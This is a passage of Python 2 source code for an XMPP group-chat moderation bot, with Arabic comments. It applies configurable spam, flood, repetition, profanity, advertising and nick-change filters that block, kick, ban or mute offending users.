                if "off" not in FILTER_Status_MSG: #فلتر الحالات السيئة مسبات و اعلانات
                        if not chat in MUC_statusr:
                         MUC_statusr[chat]={}  			
                        if Status_Sp2(status):
                                try:
                                        if not 'statusr' in MUC_statusr[chat].keys() and "حجب".decode('utf8') in FILTER_Status_MSG:
                                         filter_pres_start(m, XFiltMSG[32],type,query,iq,chat,jid,xs,cljid)                     
                                         return                                                                  
                                        if not 'statusr' in MUC_statusr[chat].keys() and "فصل".decode('utf8') in FILTER_Status_MSG:
                                         ban1(cljid, chat, XFiltMSG[31]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[32]+XFiltMSG[4],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if not 'statusr' in MUC_statusr[chat].keys() and "تغيير".decode('utf8') in FILTER_Status_MSG:                                                
                                         filter_xs_002_start(m, status.replace(status,"BAD STATUS"+" | "+"STRONG BOT"),type,query,iq,chat,jid,xs,cljid) 
                                         return 														
                                        if MUC_statusr[chat]['statusr']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[31]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[32]+XFiltMSG[4],type,query,iq,chat,jid,xs,cljid)                     
                                         return 												
                                        if MUC_statusr[chat]['statusr']=='تعطيل'.decode('utf8'):pass					
                                        if MUC_statusr[chat]['statusr']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[32],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if MUC_statusr[chat]['statusr']=='تغيير'.decode('utf8'):                                             
                                         filter_xs_002_start(m, status.replace(status,"\n"+"BAD STATUS"+" | "+"STRONG BOT"+"\n"),type,query,iq,chat,jid,xs,cljid) 
                                         return 	   
                                except:    ban1(cljid, chat, XFiltMSG[31]%("."), jid)                                                                          
		
			
		
        if type in ['chat','normal','groupchat']:
                for x in m.elements():
                        if x.name == "body": body = x.__str__()
                if not MUC_FILT.has_key(chat): MUC_FILT[chat] = {}
                if not MUC_FILT[chat].has_key('traf'): MUC_FILT[chat]['traf'] = traf
                else: MUC_FILT[chat]['traf'] += traf
                jid = m['from']
                s = [chat+'/'+jid, chat, jid, cljid]
                if hasattr(jid, 'count'):
                        if jid.count('/'): jid = jid.split('/')[0]
                if not chat in MUC_FILT3:
                        MUC_FILT3[chat] = {}
                if not jid in MUC_FILT3[chat]:
                        MUC_FILT3[chat][jid] = {"timz":0,"new":0,"top":0,"top1":0}                     
                if traf > Traffic2:
                        kick2(s, XFiltMSG[65])                        
                if not jid in MUC_FILT[chat]:
                        MUC_FILT[chat][jid]={'new':0, 't':time.time(), 'm':body,'rebzmsg':0,'timz':0}
                else:		
                 if "off" not in FILTER_MSG_SPEED:    #فلتر السرعة
                                if chat not in MUC_speed:
                                 MUC_speed[chat]={}							
                                if time.time() - MUC_FILT[chat][jid]['t'] < TimeMsG:
                                        if not 'speed' in MUC_speed[chat].keys() and "حجب".decode('utf8') in FILTER_MSG_SPEED:
                                                Muc_Filter_start(m,XFiltMSG[43]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return                                                                                                 
                                        if not 'speed' in MUC_speed[chat].keys() and "طرد".decode('utf8') in FILTER_MSG_SPEED:
                                                kick2(s, XFiltMSG[43]%(XFiltMSG[39]))
                                                return
                                        if not 'speed' in MUC_speed[chat].keys() and "فصل".decode('utf8') in FILTER_MSG_SPEED:
                                                ban1(cljid, chat, XFiltMSG[43]%(XFiltMSG[39]), jid)
                                                return
                                        if not 'speed' in MUC_speed[chat].keys() and"صامت".decode('utf8') in FILTER_MSG_SPEED:
                                                visitor2(s, "")
                                                return	                                         
                                        if MUC_speed[chat]['speed']=='فصل'.decode('utf8'):
                                                ban1(cljid, chat, XFiltMSG[43]%(XFiltMSG[39]), jid)
                                                return		
                                        if MUC_speed[chat]['speed']=='طرد'.decode('utf8'):
                                                kick2(s, XFiltMSG[43]%(XFiltMSG[39]))
                                                return	
                                        if MUC_speed[chat]['speed']=='تعطيل'.decode('utf8'):
                                                pass								
                                        if MUC_speed[chat]['speed']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[43]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return    
                                        if MUC_speed[chat]['speed']=='صامت'.decode('utf8'):
                                                visitor2(s, "")
                                                return		
												
                if "off" not in FILTER_MSG_REP:   #فلتر تكرار الرسائل
                                if chat not in MUC_rep:
                                 MUC_rep[chat]={} 						
                                if  MUC_FILT[chat][jid]['m']==body and MUC_FILT[chat][jid]['rebzmsg']>1:
                                        if not 'rep' in MUC_rep[chat].keys() and "حجب".decode('utf8') in FILTER_MSG_REP: 
                                                Muc_Filter_start(m,XFiltMSG[42]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return  
                                        if not 'rep' in MUC_rep[chat].keys() and "طرد".decode('utf8') in FILTER_MSG_REP:
                                                kick2(s, XFiltMSG[42]%(XFiltMSG[38]))
                                                return
                                        if not 'rep' in MUC_rep[chat].keys() and"صامت".decode('utf8') in FILTER_MSG_REP:
                                                visitor2(s, "")
                                                return	                                    
                                        if not 'rep' in MUC_rep[chat].keys() and "فصل".decode('utf8').decode('utf8') in FILTER_MSG_REP:
                                                ban1(cljid, chat, XFiltMSG[42]%(XFiltMSG[38]), jid)
                                                return	                                        
                                        if MUC_rep[chat]['rep']=='فصل'.decode('utf8'):
                                                ban1(cljid, chat, XFiltMSG[42]%(XFiltMSG[38]), jid)
                                                return		
                                        if MUC_rep[chat]['rep']=='طرد'.decode('utf8'):
                                                kick2(s, XFiltMSG[42]%(XFiltMSG[38]))
                                                return	
                                        if MUC_rep[chat]['rep']=='تعطيل'.decode('utf8'):
                                                pass								
                                        if MUC_rep[chat]['rep']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[42]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return                                     
                                        if MUC_rep[chat]['rep']=='صامت'.decode('utf8'):
                                                visitor2(s, "")
                                                return	   

                if "off" not in FILTER_CENSOR:    
                        if chat not in MUC_MSG:
                            MUC_MSG[chat]={}					#فلتر الرسائل السيئة مسبات و اعلانات
                        if SmartCensor5(body):#CENSOR
                                if not 'cans' in MUC_MSG[chat].keys() and "طرد".decode('utf8') in FILTER_CENSOR:
                                        kick2(s, XFiltMSG[46]%(XFiltMSG[39]))
                                        return
                                if not 'cans' in MUC_MSG[chat].keys() and "فصل".decode('utf8') in FILTER_CENSOR:
                                        ban1(cljid, chat, XFiltMSG[46]%(XFiltMSG[39]), jid)
                                        return
                                if not 'cans' in MUC_MSG[chat].keys() and "حجب".decode('utf8') in FILTER_CENSOR:
                                                Muc_Filter_start(m,XFiltMSG[46]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if not 'cans' in MUC_MSG[chat].keys() and "تغيير".decode('utf8') in FILTER_CENSOR:
                                 chat2(m, body.replace(body,"STRONG BOT FILTER"),type,query,iq,chat,jid,xs,s)
                                 return 
                                if not 'cans' in MUC_MSG[chat].keys() and"صامت".decode('utf8') in FILTER_CENSOR:
                                        visitor2(s, "")
                                        return                                  
                                if MUC_MSG[chat]['cans']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[46]%(XFiltMSG[39]), jid)
                                        return	
                                if MUC_MSG[chat]['cans']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[46]%(XFiltMSG[39]))
                                        return						
                                if MUC_MSG[chat]['cans']=='تعطيل'.decode('utf8'):
                                        pass	
                                if MUC_MSG[chat]['cans']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[46]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if MUC_MSG[chat]['cans']=='تغيير'.decode('utf8'):
                                 chat2(m, body.replace(body,"STRONG BOT FILTER"),type,query,iq,chat,jid,xs,s)
                                 return 
                                if MUC_MSG[chat]['cans']=='صامت'.decode('utf8'):
                                        visitor2(s, "")
                                        return  
                if "off" not in FILTER_MSG_NONE:    #فلتر الرسائل الفارغة
                                if chat not in NONE_MSGXX:
                                 NONE_MSGXX[chat]={}					
                                if body.isspace():
                                        if not 'none' in NONE_MSGXX[chat].keys() and "حجب".decode('utf8') in FILTER_MSG_NONE:
                                                Muc_Filter_start(m,XFiltMSG[45],type,query,iq,chat,jid,xs,s)
                                                return   
                                        if not 'none' in NONE_MSGXX[chat].keys() and "طرد".decode('utf8') in FILTER_MSG_NONE:
                                                kick2(s, XFiltMSG[44]%(XFiltMSG[39]))
                                                return
                                        if not 'none' in NONE_MSGXX[chat].keys()and "فصل".decode('utf8') in FILTER_MSG_NONE:
                                                ban1(cljid, chat, XFiltMSG[44]%(XFiltMSG[39]), jid)
                                                return
                                        if not 'none' in NONE_MSGXX[chat].keys() and"صامت".decode('utf8') in FILTER_MSG_NONE:
                                                visitor2(s, "")
                                                return
                                        if not 'none' in NONE_MSGXX[chat].keys() and "تغيير".decode('utf8') in FILTER_MSG_NONE:                                              
                                                chat2(m, body.replace(body,XFiltMSG[45]),type,query,iq,chat,jid,xs,s)
                                                return 	                                        
                                        if NONE_MSGXX[chat]['none']=='فصل'.decode('utf8'):
                                                ban1(cljid, chat, XFiltMSG[44]%(XFiltMSG[39]), jid)
                                                return		
                                        if NONE_MSGXX[chat]['none']=='طرد'.decode('utf8'):
                                                kick2(s, XFiltMSG[44]%(XFiltMSG[39]))
                                                return	
                                        if NONE_MSGXX[chat]['none']=='تعطيل'.decode('utf8'):
                                                pass								
                                        if NONE_MSGXX[chat]['none']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[45],type,query,iq,chat,jid,xs,s)
                                                return   
                                        if NONE_MSGXX[chat]['none']=='صامت'.decode('utf8'):
                                                visitor2(s, "")
                                                return
                                        if NONE_MSGXX[chat]['none']=='تغيير'.decode('utf8'):                                              
                                                chat2(m, body.replace(body,XFiltMSG[45]),type,query,iq,chat,jid,xs,s)
                                                return 		
                if "off" not in FILTER_SPACE:     
                        if chat not in SPACE_MSGX:     #فلتر الاسطر
                            SPACE_MSGX[chat]={}	
                        try: 
                         SPACEZ= int("".join(str(MUC_LIN_FILTER["MaxSpace"][chat])))						 
                        except: SPACEZ=SPACE 							
                        if body.count("\n") >= SPACEZ:
                                if not 'space' in SPACE_MSGX[chat].keys() and "حجب".decode('utf8') in FILTER_SPACE:
                                                Muc_Filter_start(m,XFiltMSG[48]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if not 'space' in SPACE_MSGX[chat].keys() and "تغيير".decode('utf8') in FILTER_SPACE:
                                        chat2(m, body.replace(body,XFiltMSG[49]),type,query,iq,chat,jid,xs,s)
                                        return 	                                 
                                if not 'space' in SPACE_MSGX[chat].keys() and "طرد".decode('utf8') in FILTER_SPACE:
                                        kick2(s, XFiltMSG[48]%(XFiltMSG[39]))
                                        return	
                                if not 'space' in SPACE_MSGX[chat].keys() and "فصل".decode('utf8') in FILTER_SPACE:
                                        ban1(cljid, chat, XFiltMSG[48]%(XFiltMSG[39]), jid)
                                        return
                                if not 'space' in SPACE_MSGX[chat].keys() and"صامت".decode('utf8') in FILTER_SPACE:
                                        visitor2(s, "")
                                        return                                 
                                if SPACE_MSGX[chat]['space']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[48]%(XFiltMSG[39]), jid)
                                        return		
                                if SPACE_MSGX[chat]['space']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[48]%(XFiltMSG[39]))
                                        return	
                                if SPACE_MSGX[chat]['space']=='تعطيل'.decode('utf8'):
                                        pass								
                                if SPACE_MSGX[chat]['space']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[48]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if SPACE_MSGX[chat]['space']=='صامت'.decode('utf8'):
                                        visitor2(s, "")
                                        return
                                if SPACE_MSGX[chat]['space']=='تغيير'.decode('utf8'):                                      
                                        chat2(m, body.replace(body,XFiltMSG[49]),type,query,iq,chat,jid,xs,s)
                                        return      
                if "off" not in FILTER_MaXMsG:    #فلتر الرسالة الطويلة
                        if chat not in MUC_FCON:
                            MUC_FCON[chat]={}
                        try: 
                         MaxMsgZ= int("".join(str(MUC_LIN_FILTER["MaxMsg"][chat])))						 
                        except: MaxMsgZ=MaXMsg	  
                        try: 
                         FloodZ= int("".join(str(MUC_LIN_FILTER["MaxFlood"][chat])))						 
                        except: FloodZ=Flood  							
                        if len(body) >= MaxMsgZ and not len(body) >= FloodZ:
                                if not 'len' in MUC_FCON[chat].keys() and "طرد".decode('utf8') in FILTER_MaXMsG:
                                        kick2(s, XFiltMSG[50]%(XFiltMSG[39]))
                                        return
                                if not 'len' in MUC_FCON[chat].keys() and "فصل".decode('utf8') in FILTER_MaXMsG:
                                        ban1(cljid, chat, XFiltMSG[50]%(XFiltMSG[39]), jid)
                                        return	
                                if not 'len' in MUC_FCON[chat].keys() and "حجب".decode('utf8') in FILTER_MaXMsG:
                                                Muc_Filter_start(m,XFiltMSG[50]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if not 'len' in MUC_FCON[chat].keys() and "تغيير".decode('utf8') in FILTER_MaXMsG:                                        
                                        chat2(m, body[0:MaxMsgZ]+XFiltMSG[51],type,query,iq,chat,jid,xs,s)
                                        return 
                                if not 'len' in MUC_FCON[chat].keys() and"صامت".decode('utf8') in FILTER_MaXMsG:
                                        visitor2(s, "")
                                        return	                                
                                if MUC_FCON[chat]['len']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[50]%(XFiltMSG[39]), jid)
                                        return	
                                if MUC_FCON[chat]['len']=='تعطيل'.decode('utf8'):
                                        pass								
                                if MUC_FCON[chat]['len']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[50]%(XFiltMSG[39]))
                                        return								
                                if MUC_FCON[chat]['len']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[50]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if MUC_FCON[chat]['len']=='تغيير'.decode('utf8'):                                      
                                        chat2(m, body[0:MaxMsgZ]+XFiltMSG[51],type,query,iq,chat,jid,xs,s)
                                        return 
                                if MUC_FCON[chat]['len']=='صامت'.decode('utf8'):
                                        visitor2(s, "")
                                        return   
                if "off" not in FILTER_FLOOD:     
                        if chat not in MUC_FCON8:
                            MUC_FCON8[chat]={}		
                        try: 
                         MaxMsgZ= int("".join(str(MUC_LIN_FILTER["MaxMsg"][chat])))						 
                        except: MaxMsgZ=MaXMsg	  
                        try: 
                         FloodZ= int("".join(str(MUC_LIN_FILTER["MaxFlood"][chat])))						 
                        except: FloodZ=Flood  									
                        if len(body) >= FloodZ:
                                if not 'len' in MUC_FCON8[chat].keys() and "فصل".decode('utf8') in FILTER_FLOOD:
                                        ban1(cljid, chat, XFiltMSG[52]%(XFiltMSG[39]), jid)
                                        return
                                if not 'len' in MUC_FCON8[chat].keys() and "طرد".decode('utf8') in FILTER_FLOOD:
                                        kick2(s, XFiltMSG[52]%(XFiltMSG[39]))
                                        return	
                                if not 'len' in MUC_FCON8[chat].keys() and "حجب".decode('utf8') in FILTER_FLOOD:

                                                Muc_Filter_start(m,XFiltMSG[52]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if not 'len' in MUC_FCON8[chat].keys() and "تغيير".decode('utf8') in FILTER_FLOOD:                                    
                                        chat2(m, body[0:FloodZ]+XFiltMSG[53],type,query,iq,chat,jid,xs,s)
                                        return
                                if not 'len' in MUC_FCON8[chat].keys() and"صامت".decode('utf8') in FILTER_FLOOD:
                                        visitor2(s, "")
                                        return                                  
                                if MUC_FCON8[chat]['len']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[52]%(XFiltMSG[39]), jid)
                                        return	
                                if MUC_FCON8[chat]['len']=='تعطيل'.decode('utf8'):
                                        pass								
                                if MUC_FCON8[chat]['len']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[52]%(XFiltMSG[39]))
                                        return								
                                if MUC_FCON8[chat]['len']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[52]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if MUC_FCON8[chat]['len']=='تغيير'.decode('utf8'):                             
                                        chat2(m, body[0:FloodZ]+XFiltMSG[53],type,query,iq,chat,jid,xs,s)
                                        return
                                if MUC_FCON8[chat]['len']=='صامت'.decode('utf8'):
                                        visitor2(s, "")
                                        return    
                if "off" not in FILTER_ADB:      #فلتر الرسائل السيئة مسبات و اعلانات
                        if chat not in MUC_adb:
                            MUC_adb[chat]={}					
                        if order_56ords(body):
                                if not 'adblock' in MUC_adb[chat].keys() and "فصل".decode('utf8') in FILTER_ADB:
                                        ban1(cljid, chat, XFiltMSG[54]%(XFiltMSG[39]), jid)
                                        return
                                if not 'adblock' in MUC_adb[chat].keys() and "طرد".decode('utf8') in FILTER_ADB:
                                        kick2(s, XFiltMSG[54]%(XFiltMSG[39]))
                                        return	
                                if not 'adblock' in MUC_adb[chat].keys() and "حجب".decode('utf8') in FILTER_ADB:
                                                Muc_Filter_start(m,XFiltMSG[54]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if not 'adblock' in MUC_adb[chat].keys() and "تغيير".decode('utf8') in FILTER_ADB:
                                        chat2(m, body.replace(''.join([c for c in ADB if c in body]),XFiltMSG[55]),type,query,iq,chat,jid,xs,s)
                                        return
                                if not 'adblock' in MUC_adb[chat].keys() and"صامت".decode('utf8') in FILTER_ADB:
                                        visitor2(s, "")
                                        return	                                
                                if MUC_adb[chat]['adblock']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[54]%(XFiltMSG[39]), jid)
                                        return	
                                if MUC_adb[chat]['adblock']=='تعطيل'.decode('utf8'):
                                        pass						
                                if MUC_adb[chat]['adblock']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[54]%(XFiltMSG[39]))
                                        return		
                                if MUC_adb[chat]['adblock']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[54]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if MUC_adb[chat]['adblock']=='تغيير'.decode('utf8'):
                                        chat2(m, body.replace(''.join([c for c in ADB if c in body]),XFiltMSG[55]),type,query,iq,chat,jid,xs,s)
                                        return
                                if MUC_adb[chat]['adblock']=='صامت'.decode('utf8'):
                                        visitor2(s, "")
                                        return	  
                if "off" not in FILTER_ANswer:  #فلتر السياسة
                        if chat not in MUC_answer:
                            MUC_answer[chat]={}				
                        if order_words(body):
                                if not 'answer' in MUC_answer[chat].keys() and "طرد".decode('utf8') in FILTER_ANswer:
                                        kick2(s, XFiltMSG[56]%(XFiltMSG[39]))
                                        return
                                if not 'answer' in MUC_answer[chat].keys() and "فصل".decode('utf8') in FILTER_ANswer:
                                        ban1(cljid, chat, XFiltMSG[56]%(XFiltMSG[39]), jid)
                                        return	
                                if not 'answer' in MUC_answer[chat].keys() and "حجب".decode('utf8') in FILTER_ANswer:
                                                Muc_Filter_start(m,XFiltMSG[56]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if not 'answer' in MUC_answer[chat].keys() and "تغيير".decode('utf8') in FILTER_ANswer:
                                        chat2(m, body.replace(''.join([c for c in MSG_BAD2 if c in body]),XFiltMSG[57]),type,query,iq,chat,jid,xs,s)
                                        return
                                if not 'answer' in MUC_answer[chat].keys() and"صامت".decode('utf8') in FILTER_ANswer:
                                        visitor2(s,"")
                                        return	                                
                                if MUC_answer[chat]['answer']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[56]%(XFiltMSG[39]), jid)
                                        return	
                                if MUC_answer[chat]['answer']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[56]%(XFiltMSG[39]))
                                        return		
                                if MUC_answer[chat]['answer']=='حجب'.decode('utf8'):
                                                Muc_Filter_start(m,XFiltMSG[56]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                                return   
                                if MUC_answer[chat]['answer']=='تغيير'.decode('utf8'):
                                        chat2(m, body.replace(''.join([c for c in MSG_BAD2 if c in body]),XFiltMSG[57]),type,query,iq,chat,jid,xs,s)
                                        return
                                if MUC_answer[chat]['answer']=='صامت'.decode('utf8'):
                                        visitor2(s,"")
                                        return	       
                if nawrs(body):
                        for i in Smail:
                         if i in body:
                          body=body.replace(i,"") 	
                        for y in rmoz:
                         if y in body:
                          body=body.replace(y,"") 				
                        body=body.lower()
                        for x in Gsmart:
                                if body.count(x):      
                                                Muc_Filter_start(m,"".join(Gsmart[x]["حجب".decode('utf8')].keys()),type,query,iq,chat,jid,xs,s)
                                                return                                              
                if nawrsx(body,chat):
                        for i in Smail:
                         if i in body:
                          body=body.replace(i,"") 	
                        for y in rmoz:
                         if y in body:
                          body=body.replace(y,"") 					
                        body=body.lower()                         
                        for x in smart[chat].keys():
                                if x in body:  
                                                Muc_Filter_start(m,"".join(smart[chat][x]["حجب".decode('utf8')].keys()),type,query,iq,chat,jid,xs,s)
                                                return    
                if checkall(body, chat):
                        for i in Smail:
                         if i in body:
                          body=body.replace(i,"") 	
                        for y in rmoz:
                         if y in body:
                          body=body.replace(y,"") 				
                        body=body.lower()                    
                        for x in BADall[chat].keys():
                                if body.count(x):                        
                                        kick2(s, "".join(BADall[chat][x]["حجب".decode('utf8')].keys()))
                                        return
                if Gcheckall(body):
                        for i in Smail:
                         if i in body:
                          body=body.replace(i,"") 	
                        for y in rmoz:
                         if y in body:
                          body=body.replace(y,"") 				
                        body=body.lower()
                        for x in GBADall:
                                if body.count(x):                        
                                        kick2(s, "".join(GBADall[x]["حجب".decode('utf8')].keys()))
                                        return    												
                MUC_FILT[chat][jid]['rebzmsg'] += 1                
                MUC_FILT[chat][jid]['m']=body
                MUC_FILT[chat][jid]['t']=time.time()	
        if type in ['chat']:   
                if not chat in MUC_FILT3:
                        MUC_FILT3[chat] = {}
                if not jid in MUC_FILT3[chat]:
                        MUC_FILT3[chat][jid] = {"top1":0} 		
                for x in m.elements():
                        if x.name == "body": body = x.__str__()		
                s = [chat+'/'+jid, chat, jid, cljid]						
                if m['to'] in MUC_FILT4['msg']:
                 body=body.lower()
                 body=body.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           					
                 if body in MUC_FILT4['msg'][m['to']].keys():	
                  Muc_Filter_start(m,"كلمة ممنوعة في الخاص",type,query,iq,chat,jid,xs,s)
                  return	


        if type in ['groupchat']: 
                if "off" not in NEWMSG_REP:		#فلتر تكرار الرسائل 
                        if chat not in MUC_MSG9:
                            MUC_MSG9[chat]={}				
                        if SameChar(body):#tkrara rsala تكرار
                                if not 'cans' in MUC_MSG9[chat].keys() and "حجب".decode('utf8') in NEWMSG_REP:
                                   Muc_Filter_start(m,XFiltMSG[59]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                   return	
                                if not 'cans' in MUC_MSG9[chat].keys() and "طرد".decode('utf8') in NEWMSG_REP:
                                        kick2(s, XFiltMSG[59]%(XFiltMSG[39]))
                                        return	
                                if not 'cans' in MUC_MSG9[chat].keys() and "فصل".decode('utf8') in NEWMSG_REP:
                                        ban1(cljid, chat, XFiltMSG[59]%(XFiltMSG[39]), jid)
                                        return
                                if not 'cans' in MUC_MSG9[chat].keys() and "تغيير".decode('utf8') in NEWMSG_REP:
                                        i = chat2(m, body.replace(body,XFiltMSG[60]),type,query,iq,chat,jid,xs,s)
                                        query.addRawXml(i.toXml())
                                        reactor.callFromThread(iq.send, xs['from'],)
                                        return
                                if not 'cans' in MUC_MSG9[chat].keys() and"صامت".decode('utf8') in NEWMSG_REP:
                                        visitor2(s,"")
                                        return	                                
                                if MUC_MSG9[chat]['cans']=='فصل'.decode('utf8'):
                                        ban1(cljid, chat, XFiltMSG[59]%(XFiltMSG[39]), jid)
                                        return	
                                if MUC_MSG9[chat]['cans']=='طرد'.decode('utf8'):
                                        kick2(s, XFiltMSG[59]%(XFiltMSG[39]))
                                        return						
                                if MUC_MSG9[chat]['cans']=='تعطيل'.decode('utf8'):
                                        pass	
                                if MUC_MSG9[chat]['cans']=='حجب'.decode('utf8'):
                                   Muc_Filter_start(m,XFiltMSG[59]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                   return	
                                if MUC_MSG9[chat]['cans']=='تغيير'.decode('utf8'):
                                        i = chat2(m, body.replace(body,XFiltMSG[60]),type,query,iq,chat,jid,xs,s)
                                        query.addRawXml(i.toXml())
                                        reactor.callFromThread(iq.send, xs['from'],)
                                        return
                                if MUC_MSG9[chat]['cans']=='صامت'.decode('utf8'):
                                        visitor2(s,"")
                                        return	                                
                if "off" not in FILTER_SPAM2:     #فلتر السبام
                        if chat not in MUC_SPAM2:
                            MUC_SPAM2[chat]={}					
                        if body.count(" "):
                                if time.time() - MUC_FILT[chat][jid]['t'] < TimeMsG1 and hackbot11(MUC_FILT[chat][jid]['m'], body):
                                        if not 'spam2' in MUC_SPAM2[chat].keys() and "حجب".decode('utf8') in FILTER_SPAM2:
                                         Muc_Filter_start(m,XFiltMSG[61]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                         return	
                                        if not 'spam2' in MUC_SPAM2[chat].keys() and "تغيير".decode('utf8') in FILTER_SPAM2:
                                                i = chat2(m, body.replace(body,XFiltMSG[62]),type,query,iq,chat,jid,xs,s)
                                                query.addRawXml(i.toXml())
                                                reactor.callFromThread(iq.send, xs['from'],)
                                                return                                        
                                        if not 'spam2' in MUC_SPAM2[chat].keys() and "طرد".decode('utf8') in FILTER_SPAM2:
                                                kick2(s, XFiltMSG[61]%(XFiltMSG[39]))
                                                return	
                                        if not 'spam2' in MUC_SPAM2[chat].keys() and "فصل".decode('utf8') in FILTER_SPAM2:
                                                ban1(cljid, chat, XFiltMSG[61]%(XFiltMSG[39]), jid)
                                                return
                                        if not 'spam2' in MUC_SPAM2[chat].keys() and"صامت".decode('utf8') in FILTER_SPAM2:
                                                visitor2(s,"")
                                                return	                                        
                                        if MUC_SPAM2[chat]['spam2']=='فصل'.decode('utf8'):
                                                ban1(cljid, chat, XFiltMSG[61]%(XFiltMSG[39]), jid)
                                                return	
                                        if MUC_SPAM2[chat]['spam2']=='طرد'.decode('utf8'):
                                                kick2(s, XFiltMSG[61]%(XFiltMSG[39]))
                                                return													
                                        if MUC_SPAM2[chat]['spam2']=='تعطيل'.decode('utf8'):
                                                pass	
                                        if MUC_SPAM2[chat]['spam2']=='حجب'.decode('utf8'):
                                         Muc_Filter_start(m,XFiltMSG[61]%(XFiltMSG[41]),type,query,iq,chat,jid,xs,s)
                                         return	
                                        if MUC_SPAM2[chat]['spam2']=='صامت'.decode('utf8'):
                                                visitor2(s,"")
                                                return
                                        if MUC_SPAM2[chat]['spam2']=='تغيير'.decode('utf8'):
                                                i = chat2(m, body.replace(body,XFiltMSG[62]),type,query,iq,chat,jid,xs,s)
                                                query.addRawXml(i.toXml())
                                                reactor.callFromThread(iq.send, xs['from'],)
                                                return                                           								
								
                try: 
                        if jid in CHMSG[chat].keys():
                         Muc_Filter_startx(m,"".join(CHMSG1[chat].keys()).split(jid+" ")[1].split("#")[0],type,query,iq,chat,jid,xs,s)
                         return	                                          
                except: pass
                if "no" not in FILTER_GOOD_LANG:   #فلتر الكتابة باللغات المعروفة
                        if not chat in MUC_AR_EN:
                         MUC_AR_EN[chat]=['تعطيل'.decode('utf8')]					
                        if MUC_ARABIC(body,chat):                        
                                if 'تفعيل'.decode('utf8') in MUC_AR_EN[chat]:
                                         Muc_Filter_start(m,X_Filter_Ar_En[4],type,query,iq,chat,jid,xs,s)
                                         return	
                                if 'تعطيل'.decode('utf8') in MUC_AR_EN[chat]:
                                        pass                                
                                if 'تفعيل'.decode('utf8') in MUC_AR_EN[chat]:                                
                                         Muc_Filter_start(m,X_Filter_Ar_En[4],type,query,iq,chat,jid,xs,s)
                                         return		


								   
        elif type in [None]:

                s = [chat+'/'+m['from'], chat, m['from'], cljid]		
                jid = get_true_jid(m['from'])
                if not chat in FILTER_chang: FILTER_chang[chat]={}
                if not jid in FILTER_chang[chat].keys():
                 FILTER_chang[chat][jid]={"nick":nick,"status":status,"time":time.time(),"len":0,"len1":0}
                ni_aa =  test_chang_nick(nick,chat,jid)	
                st_aa =  test_chang_status(status,chat,jid) 				
                if "off" not in Filter_chang_nick: 	
                 if ni_aa(nick,chat,jid):
                  kick1(s, "ممنوع تغيير الاسماء داخل الروم \n STRONG BOT [2022]")
                  return				  
                if "off" not in Filter_chang_status: 	
                 if st_aa(status,chat,jid):			 
                  kick1(s, "ممنوع تغيير الاسماء داخل الروم \n STRONG BOT [2022]")
                  return	
                if "off" not in Filter_speed_chang_nick: 				  
                 if speed_chang_nick(ni_aa,nick,chat,jid):		
                  kick1(s, "ممنوع تغيير الاسماء بصورة سريعة داخل الروم \n STRONG BOT [2022]")
                  return	
                if "off" not in Filter_speed_chang_status: 				  
                 if speed_chang_status(st_aa,status,chat,jid):								  
